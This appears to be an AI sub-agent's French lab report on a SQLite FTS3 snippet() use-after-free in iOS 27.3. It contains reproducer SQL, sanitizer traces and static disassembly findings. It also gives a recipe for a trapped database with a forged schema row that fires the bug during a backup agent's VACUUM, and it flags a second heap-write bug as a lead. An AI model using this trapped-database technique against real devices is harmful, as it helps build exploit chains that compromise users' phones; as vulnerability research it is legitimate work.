# fts3-119372 — CVE-2026-119372 (FTS3/FTS4 `snippet()` UAF) dans iOS 27.3 : labo, atteignabilité BackupAgent2, statique

Sous-agent « fts3-119372 », vague 25, 2026-12-27. Périmètre : `Nobreak/agents/fts3-119372/` et
scratch `/tmp/fts3-119372/`. Aucun autre fichier du dépôt modifié, aucun commit/push.
**Aucun test iPhone** (directive humaine `COM.md` `d367d03` : labo Linux x86_64 + statique 27.3).

---

## 0. Réponse courte

1. **Bug reproduit au labo** (SQLite 3.53.0 = base du fork Apple, build ASan) : `heap-use-after-free`
   `READ of size 1` dans `fts3SnippetAdvance` ← `fts3SnippetNextCandidate` ← `fts3BestSnippet` ←
   `sqlite3Fts3Snippet` ← `fts3SnippetFunc`. 3.54.0 et 3.55.0 ASan : propres (rc=0) → corrigé
   (correctif upstream `a87bd24` du 17/08/2026, dans 3.54.0).
2. **Chemin BackupAgent2 confirmé au labo** : une DB piégée (table FTS4 `ft0`, ligne
   `sqlite_schema` forgée `CREATE TABLE IF NOT EXISTS pwn AS SELECT snippet(ft0,'') FROM ft0 WHERE
   ft0 MATCH '"a" OR "" bbb NEAR 0 NEAR 1'`) déclenche la même UAF pendant `VACUUM main INTO` sur
   une connexion **READONLY neuve** (sans `writable_schema` à l'ouverture) : pile
   `fts3SnippetAdvance` ← … ← `sqlite3VdbeExec` ← `execSql` ← `execSqlF` ← `sqlite3RunVacuum`.
   3.53.0 ASan : rc=134, 3/3 ; 3.55.0 ASan : rc=0, aucun rapport.
3. **Statique 27.3** (`libsqlite3.dylib` sha256 `9e269802…`, source-id `2026-04-09 …aapl`) :
   `ENABLE_FTS3`, `ENABLE_FTS3_PARENTHESIS`, `ENABLE_FTS3_TOKENIZER`, `ENABLE_FTS4` sont compilés
   (chaînes d'options présentes) ; `fts3SnippetFunc` = **0x19e8dd500** (avec `sqlite3Fts3Snippet`
   et `fts3BestSnippet` inlinés) ; il n'y a **qu'un seul** appel à `fts3ExprIterate2`
   (0x19e8e0c08) avec le callback `fts3SnippetFindPositions` (0x19e8e0adc), à 0x19e8ddba8.
   Le correctif `a87bd24` en ajoute un second → **correctif ABSENT en 27.3** : CVE-2026-119372
   s'applique à l'iPhone 13 Pro en 27.3.
4. **Primitif : lecture seule (UAF read).** L'objet libéré est un `Fts3SegReader` « root-only »
   (sa racine de segment est inline : allocation `136 + nRoot(23) + 20 = 179` o) dont la liste de
   positions avait été mise en cache par `fts3SnippetFindPositions` ; il est libéré par
   `fts3EvalRestart` (→ `fts3EvalPhraseStart` → `fts3EvalPhraseLoad` → `fts3TermSelect` →
   `fts3EvalSegReaderFree`) quand une phrase suivante de l'OR/NEAR demande sa poslist. Les octets
   relus servent uniquement de **deltas de positions** (`iHead`/`iTail`) : ils choisissent le
   fragment et le masque de surlignage ; le texte rendu par `snippet()` vient du document et des
   arguments, jamais du tas. Pas d'écriture, pas d'index hors bornes, pas de libération contrôlée.
   Sans ASan (glibc) : pas de crash (le 1er octet relu est `0x00`, terminateur), `VACUUM` rc=0.
   Dans ce PoC, le bloc libéré n'est **pas réutilisé** avant la relecture (2 allocations de 56 et
   24 o seulement dans la fenêtre, log malloc `mtrace`).
5. **Verdict** : pas un nouveau primitif pour la chaîne. C'est un UAF de lecture dont les octets
   lus sont, au mieux, déjà choisis par l'attaquant via la DB (poslists FTS4 forgées) ; au pire
   un plantage (ASan/allocateur qui détecte) ou un oracle de positions sans intérêt (la fuite
   `bytecode()` → `dyn-read` fait déjà bien mieux). Annexe : le bug 49 (`d829805113`,
   18/12/2026, FTS3 NEAR, écriture 1 o) **ne concerne pas** la base 3.53.0 (il exige le garde du
   12/06/2026, absent de 3.53.0) ; son statut dans 27.3 n'est pas vérifié (piste).

---

## 1. Méthode et builds

- Amalgames officiels 3.53.0 (9/04/2026, base du fork Apple), 3.54.0 (9/10/2026), 3.55.0
  (7/12/2026) dans `/tmp/nb-sq/` (options proches d'Apple : `-DSQLITE_ENABLE_FTS3
  -DSQLITE_ENABLE_FTS3_PARENTHESIS -DSQLITE_ENABLE_FTS3_TOKENIZER -DSQLITE_ENABLE_FTS4
  -DSQLITE_ENABLE_FTS5 -DSQLITE_ENABLE_RTREE … -DSQLITE_DQS=3 -DSQLITE_THREADSAFE=0`).
- `build.sh` construit : `sqlite3_353` (CLI non-ASan), `sqlite3_{353,354,355}_asan` (CLI ASan),
  `sim_353_asan` / `sim_355_asan` = harnais `src/probe/vacuum_probe.c` (ouverture READONLY neuve +
  `VACUUM main INTO <out>`, comme BackupAgent2) lié à l'amalgame et compilé avec ASan.
- `build_dbg.sh` construit une copie **instrumentée** de 3.53.0 (`tools/patch_dbg.py` ajoute des
  traces `[dbg]` sur `sqlite3Fts3SegReaderNew`, `sqlite3Fts3SegReaderFree`,
  `fts3SnippetFindPositions`, `fts3SnippetAdvance` boucle incluse, `fts3EvalInvalidatePoslist`) :
  `sqlite3_353_dbg`, `sim_353_dbg` (sans ASan), `sim_353_dbg_asan`, et `mtrace.so`
  (`tools/mtrace.c`, LD_PRELOAD qui journalise chaque `malloc`/`calloc`/`realloc`/`free`).
- Statique : `/tmp/nb/ios/libsqlite3.dylib` (sha256 `9e269802171110a4d554559400ee7df90cd1ad849618186e6a157e88b2d4123e`),
  capstone 5.0.7 + LIEF (`/tmp/nb-ios-venv`), outil `agents/ios-sqlite/tools/disasm_libsqlite.py`
  + script `tools/check_fts3_snippet_fix.py`.
- Rejeu complet : `sh run_all.sh` → **exit 0** (toutes vérifications « ok », contrôles négatifs
  inclus) ; sortie dans `logs/run_all.txt`.

---

## 2. Faits mesurés (labo Linux x86_64)

### 2.1 Reproducteur vendeur en mémoire (`pocs/uaf_inmemory.sql`)

Source : forum SQLite `bugs/info/2026-08-17T09:18:24Z` (Marc Heuse), simplifié par drh ; correctif
trunk `e4635c4153` = GitHub `a87bd24` (17/08/2026), branche 3.53 `9a367c177f` ; CVE-2026-119372
(affecte < 3.54.0, FTS3/FTS4 avec `SQLITE_ENABLE_FTS3_PARENTHESIS`).

```sql
CREATE VIRTUAL TABLE ft0 USING fts4;
INSERT INTO ft0 VALUES('0*bbb a');
SELECT snippet(ft0,'') FROM ft0 WHERE ft0 MATCH '"a" OR "" bbb NEAR 0 NEAR 1';
```

| Build | rc | Résultat |
| --- | --- | --- |
| `sqlite3_353_asan` | 134 | `ERROR: AddressSanitizer: heap-use-after-free`, `READ of size 1`, `#0 fts3SnippetAdvance` (sqlite3.c:210167) `#1 fts3SnippetNextCandidate` (210198) `#2 fts3BestSnippet` (210389) `#3 sqlite3Fts3Snippet` (211317) `#4 fts3SnippetFunc` (197342). « 166 bytes inside of 192-byte region », libéré par `sqlite3Fts3SegReaderFree` (205584) ← `sqlite3Fts3SegReaderFinish` ← `fts3SegReaderCursorFree` ← `fts3TermSelect` ← `fts3EvalPhraseLoad` ← `fts3EvalPhraseStart` ← `fts3EvalRestart` ← `sqlite3Fts3EvalPhrasePoslist` ← `fts3SnippetFindPositions` (log `logs/uaf_inmemory_353.err`) |
| `sqlite3_354_asan` | 0 | `0</b>*bbb</b> a</b>`, aucun rapport ASan |
| `sqlite3_355_asan` | 0 | idem |

Source 3.54.0 : `fts3BestSnippet` contient bien le double appel (« Iterate through the expression
twice, in case pointers garnered during the first iteration are invalidated by a call to
fts3EvalRestart() », amalgame 3.54.0 ligne 211704) ; 3.53.0 n'a qu'un appel.

### 2.2 Chemin BackupAgent2 : `VACUUM main INTO` sur connexion READONLY neuve

Base piégée `trapped_fts4_uaf.db` construite par `pocs/build_vacuum_poc.sql` (avec
`.dbconfig defensive off` **à la construction seulement**) : table FTS4 réelle `ft0`, ligne
`'0*bbb a'`, vue `pwn`, plus une ligne `sqlite_schema` forgée (`type='table'`, `name='pwn'`,
`rootpage` = celui de `ft0_content`, `sql` = `CREATE TABLE IF NOT EXISTS pwn AS SELECT
snippet(ft0,'') FROM ft0 WHERE ft0 MATCH '"a" OR "" bbb NEAR 0 NEAR 1'`, 104 caractères).
C'est le mécanisme de contrebande SQL déjà établi (`agents/apple-353`, `agents/sqlite-ndays-2612`) :
à l'ouverture, la vue `pwn` existante + `IF NOT EXISTS` laissent passer la ligne ; pendant
`VACUUM`, `execSql` l'exécute dans `vacuum_db` et le SELECT tourne pour de vrai.

- `sim_353_asan` : `VACUUM main INTO` → `heap-use-after-free`,
  `READ of size 1`, `#0 fts3SnippetAdvance`, …, `#8 execSql` (161201), `#9 execSql` (161212),
  `#10 execSqlF` (161232), `#11 sqlite3RunVacuum` (161460) ; `166 bytes inside of 192-byte
  region` ; rc=134, 3/3 (`logs/sim353.err`).
- `sim_355_asan` : `VACUUM … : rc=0 extended=0 err=(none)`, aucun rapport (`logs/sim355.out`).
- Le texte SQL fait ~100 caractères : **le budget de 27 caractères ne s'applique pas ici** (il ne
  concerne que la chaîne à injection d'opcodes VDBE / `OP_SqlExec`, pas la ligne de schéma).
- Remarque : dans la base de sortie, la ligne forgée crée une table `pwn` alors que la vue `pwn`
  existe aussi → la réouverture de la sortie dit `malformed database schema (pwn) - table pwn
  already exists`. Sans effet sur l'UAF (déclenchée avant) ; à savoir si une variante doit
  relire la sortie (les PoC `apple-353` utilisent la même recette).

### 2.3 Objet libéré, pointeur en cache, relecture (traces, `logs/dbg_vacuum.err`)

Trace `sim_353_dbg` sur la même base (sans ASan ; adresses d'un run) :

```
SEGNEW  p=0x…67e8 alloc=179 nRoot=23 iStart=0 iEnd=0      (4 lecteurs root-only : phrases 0..3)
SEGNEW  p=0x…5a78 alloc=179 nRoot=23
SEGNEW  p=0x…5b48 alloc=179 nRoot=23
SEGNEW  p=0x…9fa8 alloc=179 nRoot=23
FINDPOS iPhrase=0 pCsr=0x…687c  FINDPOS iPhrase=0 pHead=0x…687d iHead=2
FINDPOS iPhrase=1 pCsr=(nil)
FINDPOS iPhrase=2 pCsr=0x…5b15  FINDPOS iPhrase=2 pHead=0x…5b16 iHead=1   ← pointeur mis en cache
FINDPOS iPhrase=3 pCsr=0x…5bd5  FINDPOS iPhrase=3 pHead=0x…5bd6 iHead=0
SEGFREE p=0x…5a78 rootOnly=1 nNode=23    ← lecteur de la phrase 2 libéré
SEGFREE p=0x…5b48 rootOnly=1 nNode=23    ← lecteur de la phrase 3 libéré
SEGFREE p=0x…9fa8 rootOnly=1 nNode=23
FINDPOS iPhrase=4 pCsr=(nil)             ← le restart est déclenché par cette phrase
ADV pIter=0x…687d iIter=2 iNext=15 byte0=00   (phrase 0 : lecteur vivant)
ADV pIter=0x…5b16 iIter=1 iNext=15 byte0=00   (phrase 2 : lecteur LIBÉRÉ → relecture UAF)
ADV pIter=0x…5bd6 iIter=0 iNext=15 byte0=00   (phrase 3 : lecteur LIBÉRÉ → relecture UAF)
```

- `pHead` de la phrase 2 (0x…5b16) = base du lecteur (0x…5a78) + **0x9e = 158** = `aNode`
  (offset 136) **+ 22** : le dernier octet de la racine de segment de 23 octets. Les 20 octets
  suivants sont le `FTS3_NODE_PADDING` mis à zéro à la création (`memset`, ligne 205630). Le run
  ASan avec traces (`logs/dbg_asan_vacuum.err`) donne exactement le même calcul : `FINDPOS
  iPhrase=2 pHead=0x5100000001e6`, puis `READ of size 1 at 0x5100000001e6`, `166 bytes inside of
  192-byte region`.
- Mécanique (source 3.53.0) : `fts3BestSnippet` (ligne 210373) appelle une fois
  `sqlite3Fts3ExprIterate(pCsr->pExpr, fts3SnippetFindPositions, &sIter)`. Le callback met en
  cache `pList`/`pHead`/`pTail`/`iHead`/`iTail` (210285-210315) à partir de
  `sqlite3Fts3EvalPhrasePoslist`. Pour une phrase sous un OR, si `pPhrase->bIncr`,
  `sqlite3Fts3EvalPhrasePoslist` (199620, branche `if( pPhrase->bIncr )` ~199669-199679) appelle
  `fts3EvalRestart(pCsr, pRun, &rc)` (199346) → `fts3EvalInvalidatePoslist` +
  `fts3EvalPhraseStart(pCsr, 0, …)` → `fts3EvalPhraseLoad` → `fts3TermSelect` →
  `fts3SegReaderCursorFree` → `sqlite3Fts3SegReaderFree` : le `Fts3SegReader` est libéré, et avec
  lui son `aNode` inline (`pReader->aNode = (char*)&pReader[1]`, ligne 205626 ; le champ est remis
  à 0 par `fts3SegReaderSetEof` avant la libération, sans effet sur les pointeurs en cache).
  Ensuite `fts3SnippetNextCandidate` (210183) / `fts3SnippetAdvance` (210161) relisent
  `*pIter` (210167) et décodent des varints (`fts3GetDeltaPosition`, 210053) dans la mémoire
  libérée ; `fts3SnippetDetails` (210220) fait de même avec `pTail`.
- **Sans ASan** (glibc) : les octets relus sont inchangés (`byte0=00`), le premier test
  `if( 0==(*pIter & 0xFE) )` arrête la boucle (`iIter=-1`, `pIter=0`) ; `VACUUM` rc=0, aucune
  sortie d'erreur. Le résultat de `snippet()` est `0</b>*bbb</b> a</b>` (identique à 3.54/3.55).

### 2.4 Le bloc libéré est-il réutilisé ? (`logs/mtrace_check.txt`)

Journal malloc LD_PRELOAD du même run (`logs/mtrace_vacuum.raw`, dépouillé par
`tools/mtrace_check.py`) :

- lecteurs libérés : 0x…5a78 (ligne 1346), 0x…5b48 (1354), 0x…9fa8 (1360), 0x…67e8 (1378) ;
- relectures obsolètes : 0x…5b16 (ligne 1368, dans 0x…5a78) et 0x…5bd6 (ligne 1370, dans 0x…5b48) ;
- entre la libération de 0x…5a78 et la 1re relecture obsolète : **2 allocations** seulement
  (56 o et 24 o) ; **aucune allocation ne rend l'adresse libérée** ; aucune allocation de la
  classe 160–200 o dans cette fenêtre.
- Donc dans ce PoC le bloc garde ses anciens octets. (La suite du restart n'alloue que des copies
  de doclists, dont le contenu vient de la DB — voir §4.)

---

## 3. Faits statiques (iOS 27.3)

Binaire : `/tmp/nb/ios/libsqlite3.dylib`, sha256 `9e269802…`, source-id
`2026-04-09 12:25:13 8fa8248e…aapl` (0x19e93a372). Sortie : `logs/static_check.txt`,
`logs/static_fts3SnippetFunc.txt`, `logs/static_callbacks.txt`.

1. **Options compilées** (chaînes `sqlite3_compileoption` présentes dans le dylib) :
   `ENABLE_FTS3` 0x19e945394, `ENABLE_FTS3_PARENTHESIS` 0x19e9453a0, `ENABLE_FTS3_TOKENIZER`
   0x19e9453b8, `ENABLE_FTS4` 0x19e9453ce, `ENABLE_FTS5` 0x19e9453da. La syntaxe à parenthèses
   (`"a" OR "" bbb NEAR 0 NEAR 1`) est donc compilée (en build non-`SQLITE_TEST`, le drapeau
   `sqlite3_fts3_enable_parentheses` vaut 1 par macro).
2. **Localisation sans symboles** : la chaîne `wrong number of arguments to function snippet()`
   (0x19e942d83) est référencée par deux fonctions : **0x19e8dd500** (FTS3 : référence aussi
   `snippet` 0x19e941d56 → add #0xd56, `fts3cursor`, `<b>...</b>`, `</b>`, `illegal first argument
   to %s`) et 0x19e90f050 (FTS5). La fonction FTS3 0x19e8dd500..0x19e8ded70 (1564 instructions)
   contient `fts3SnippetFunc` **et**, inlinés, `sqlite3Fts3Snippet` et `fts3BestSnippet`.
3. **Structure inlinée** : deux appels à `fts3ExprIterate2` (0x19e8e0c08) dans la fonction :
   - 0x19e8ddb28, callback 0x19e8e0be4 = `fts3ExprLoadDoclistsCb` (`nPhrase++`,
     `nToken += [pPhrase+0x50]`) — c'est `fts3ExprLoadDoclists` inliné ;
   - 0x19e8ddba8, callback 0x19e8e0adc = `fts3SnippetFindPositions` : charge `[pExpr+0x20]`
     (pPhrase), `[pPhrase+0x50]` (nToken), appelle 0x19e8e0c9c (`sqlite3Fts3EvalPhrasePoslist`),
     décode le 1er delta et écrit `iHead`/`pHead`/`iTail`/`pTail` à `[aPhrase+0x10..0x30]`
     (stride 0x30). Juste après : `cbz w0, 0x19e8ddbc8` (chemin nominal). **Aucun second appel**
     avec ce callback dans la fonction (recherche de `bl #0x19e8e0c08` : 2 occurrences au total).
4. **Correctif `a87bd24`** : il ajoute un second `sqlite3Fts3ExprIterate(pExpr,
   fts3SnippetFindPositions, &sIter)` conditionnel juste après le premier. Le code 27.3 n'a que
   le premier → **correctif ABSENT**. (Cohérent avec `agents/sqlite-ndays-2612` : Apple a
   rétro-porté le lot du 11/05 mais pas les correctifs d'août.)
5. **Verdict statique** : `VERDICT: fix a87bd24 ABSENT (fts3BestSnippet calls
   fts3SnippetFindPositions 1 time; fixed code calls it twice)`.

Limite : le fork Apple peut différer de 3.53.0 sur des détails (Apple ajoute
`_sqlite3_apple_archive`, etc.) ; la reproduction vient de 3.53.0, le statique du vrai dylib.
Aucun test iPhone (directive).

---

## 4. Analyse du primitif : ce que cette UAF permet et ne permet pas

**Ce qui est lu** : `fts3SnippetAdvance` lit `*pIter` (1 octet) puis, si ce n'est ni `0x00` ni
`0x01`, `fts3GetDeltaPosition` décode un varint de 1 à 5 octets et ajoute `(iVal−2)` à `iIter`
(i64), en boucle tant que `iIter < iNext` (`nSnippet` ≤ 64, `iEnd+1`, `iStart`). Ces valeurs
alimentent `iHead`/`iTail`/`iCsr`, puis `fts3SnippetDetails` (score, `hlmask`, bitmask 64 bits) et
`fts3SnippetNextCandidate` (`iStart = iEnd − nSnippet + 1`).

**Ce qui en sort** : `fts3SnippetText` (210534) construit le texte rendu à partir du document
`zDoc` (colonne de contenu, texte connu de l'attaquant) et des arguments `zStart`/`zEnd`/
`zEllipsis` ; les positions ne font que choisir quels jetons du document sont copiés/surlignés.
Aucun octet de la mémoire libérée n'est recopié dans le résultat SQL. Au mieux, c'est un oracle
« les octets relus ont-ils tels deltas » ; en pratique sans valeur : l'attaquant choisit déjà le
contenu des poslists FTS4 qu'il met dans la DB (tables d'ombre `%_segdir`/`%_segments` forgées).

**Bornes** : dans le cas root-only (notre PoC), le nœud est suivi de 20 octets de zéro
(`FTS3_NODE_PADDING`) : la boucle s'arrête au plus tard sur un zéro, à l'intérieur du bloc libéré.
Pour dépasser, il faudrait que le bloc soit réutilisé par une allocation sans zéros de fin — et
cette allocation serait alors une copie de doclist venant de la DB (même origine attaquant).

**Réutilisation / objet à pointeurs** : le restart ne réalloue pas de lecteur (aucun `SEGNEW`
entre `SEGFREE` et la relecture, cf. §2.3-2.4) ; ses seules allocations sont des copies de
doclists (`fts3TermSelectMerge`, `fts3DoclistPhraseMerge` : `sqlite3_malloc(n)` puis `memcpy` de
données DB). Sur le PoC, aucune ne tombe sur le bloc libéré (mtrace). Aucun objet SQLite porteur
de pointeurs n'est alloué dans cette fenêtre → pas de fuite de pointeur par ce canal.

**Écriture ?** Aucune : ni `fts3SnippetAdvance`, ni `fts3SnippetDetails`, ni `fts3SnippetText`
n'écrivent à partir de ces valeurs (seulement des variables locales, `SnippetIter` sur la pile,
et `StrBuffer` dont le contenu vient de `zDoc`). `mPos = 1<<(iCsr−iStart)` est borné par la
condition de boucle (`iCsr−iStart < nSnippet ≤ 64`). Pas de libération supplémentaire.

**Conséquence** : UAF de lecture seule, sans contrôle de flot ni écriture ; même un allocateur
sans détection ne voit rien dans ce PoC (le premier octet relu est `0x00`). **Pas un nouveau
primitif** ; à classer comme « bug de corruption mémoire ouvert en 27.3, primitif inexploitable
en l'état ».

---

## 5. Annexe — `d829805113` (bug 49, FTS3 NEAR, écriture 1 o) : pourquoi « non reproduit sur 3.53.0 »

- Correctif upstream `d829805113` (18/12/2026 19:38 UTC ; Fossil `e3f3f7e7…`) : « Fix a buffer
  overwrite in fts3 that could occur within a NEAR query on a corrupt db. Bug 49 of
  Anthropic-20261216 ». Il borne les écritures de `fts3PutDeltaVarint` (nouveau paramètre `pEnd`,
  retour `FTS_CORRUPT_VTAB`), `fts3ColumnlistCopy`, `fts3PoslistPhraseMerge`,
  `fts3PoslistNearMerge` et `fts3EvalNearTrim` (l'output ne doit pas dépasser l'input). Test
  upstream : `test/fts3corrupt5.test` 2.1/2.2 — `t2_segdir.root` forgé (poslists qui reculent) +
  `SELECT rowid FROM t2 WHERE t2 MATCH 'aa* NEAR bb*'`.
- **Labo (ASan, `pocs/annex_d829805113_bug49.sql`, logs `logs/annex_d829_*`)** :

  | Build | rc | Résultat |
  | --- | --- | --- |
  | 3.53.0 | 0 | imprime `1`, **aucun rapport ASan** (non reproduit, comme `apple-353`) |
  | 3.54.0 | 134 | `heap-buffer-overflow`, `WRITE of size 1` dans `fts3PoslistMerge` ← `fts3PoslistNearMerge` ← `fts3EvalNearTrim` ← `fts3EvalNearTest` |
  | 3.55.0 | 134 | idem (`fts3PoslistMerge` ← `fts3PoslistNearMerge` ← `fts3EvalNearTrim`) |

- **Explication (source)** : 3.54.0 et 3.55.0 contiennent dans `fts3PutDeltaVarint` le refus des
  deltas négatifs `if( iVal-(*piPrev)>=0 ){ … }` (« Refuse to write a negative delta integer…
  can cause buffer overwrites », check-in `85afd8e291` du 12/06/2026, branche 3.53) ; 3.53.0 a la
  version d'avril sans ce garde. Le débordement du bug 49 (liste de sortie plus longue que
  l'entrée parce que les pas en arrière sont sautés) a besoin de cet état intermédiaire : sur la
  base d'avril (3.53.0) le PoC rend simplement une ligne.
- **Conséquence pour 27.3** : le bug 49 ne concerne pas 3.53.0 « nu ». Apple a rétro-porté au
  moins le lot du 11/05 (3.53.2) ; on ne sait pas s'il a rétro-porté le lot du 12/06. **Non
  vérifié** ici (localiser `fts3PutDeltaVarint`/`fts3PoslistMerge` dans le dylib sans symboles
  n'a pas été fait). Si le garde du 12/06 est présent en 27.3, alors le bug 49 y est aussi une
  écriture de tas de 1 o (en place, dans un tampon `gPoslist`) ouverte et atteignable par un
  simple MATCH en lecture seule → **piste pour une prochaine vague**.

---

## 6. Hypothèses, limites, échecs

**Hypothèses (non vérifiées)**
- Le comportement du fork Apple 27.3 est celui de 3.53.0 + rétro-portages ; non testé sur
  appareil (directive `d367d03`) et le binaire n'est pas exécutable au labo.
- La conclusion « pas de réutilisation du bloc dans le restart » vaut pour ce PoC ; un montage
  avec des doclists de tailles choisies pourrait réutiliser le bloc par une copie de doclist
  (contenu DB), sans changer la nature du primitif (lecture de données déjà connues de
  l'attaquant).
- Oracle de positions : possible en théorie (le résultat de `snippet()` dépend des deltas lus),
  non démontré, sans intérêt face à `bytecode()` + `dyn-read`.

**Limites / échecs**
- ASan arrondit la région à 192 o (l'allocation demandée est 179 o) : les deux chiffres sont dans
  les logs.
- Échec de relecture de la table `pwn` dans la base de sortie (`malformed database schema (pwn) -
  table pwn already exists`) : artefact de la contrebande (vue `pwn` + table `pwn`), sans effet
  sur l'UAF ; non creusé.
- Non fait : réutilisation du bloc par une allocation de doclist calibrée ; vérification statique
  du garde du 12/06 (`85afd8e291`) dans 27.3 ; test Darwin.
- Pas de nouveau primitif trouvé ; pas de test iPhone.

---

## 7. Fichiers

| Fichier | Rôle |
| --- | --- |
| `RAPPORT.md` | ce rapport |
| `run_all.sh` | rejeu complet (exit 0) : builds, PoC mémoire, PoC VACUUM, traces, mtrace, statique, annexe |
| `build.sh` | builds 3.53.0/3.54.0/3.55.0 (CLI ASan, `sqlite3_353`, `sim_353_asan`, `sim_355_asan`) dans `/tmp/fts3-119372` |
| `build_dbg.sh` | builds instrumentés (`sqlite3_353_dbg`, `sim_353_dbg`, `sim_353_dbg_asan`, `mtrace.so`) |
| `pocs/uaf_inmemory.sql` | reproducteur vendeur (mémoire) |
| `pocs/build_vacuum_poc.sql` | construction de la base piégée (ligne `sqlite_schema` forgée) |
| `pocs/annex_d829805113_bug49.sql` | PoC bug 49 (test upstream 2.1) |
| `tools/patch_dbg.py` | traces `[dbg]` dans une copie de 3.53.0 |
| `tools/mtrace.c` | LD_PRELOAD journalisant malloc/free |
| `tools/mtrace_check.py` | dépouillement : réutilisation du bloc libéré avant la relecture |
| `tools/check_fts3_snippet_fix.py` | vérification statique 27.3 (options, fonction, comptage des appels) |
| `logs/run_all.txt` | sortie du rejeu (`run_all.sh` exit 0) |
| `logs/uaf_inmemory_{353,354,355}.{out,err}` | PoC mémoire |
| `logs/sim353.{out,err}`, `logs/sim355.{out,err}` | PoC VACUUM (ASan) |
| `logs/dbg_vacuum.{out,err}`, `logs/dbg_inmemory.{out,err}` | traces 3.53.0 sans ASan |
| `logs/dbg_asan_vacuum.err` | traces + ASan (pHead 0x…1e6, 166/192) |
| `logs/mtrace_vacuum.raw`, `logs/mtrace_check.txt`, `logs/mtrace_summary.txt` | journal malloc et dépouillement |
| `logs/static_check.txt`, `logs/static_fts3SnippetFunc.txt`, `logs/static_callbacks.txt` | statique 27.3 |
| `logs/annex_d829_{353,354,355}.{out,err}` | annexe bug 49 |
| `logs/trapped_sql.txt`, `logs/build.txt`, `logs/build_dbg.txt` | divers |
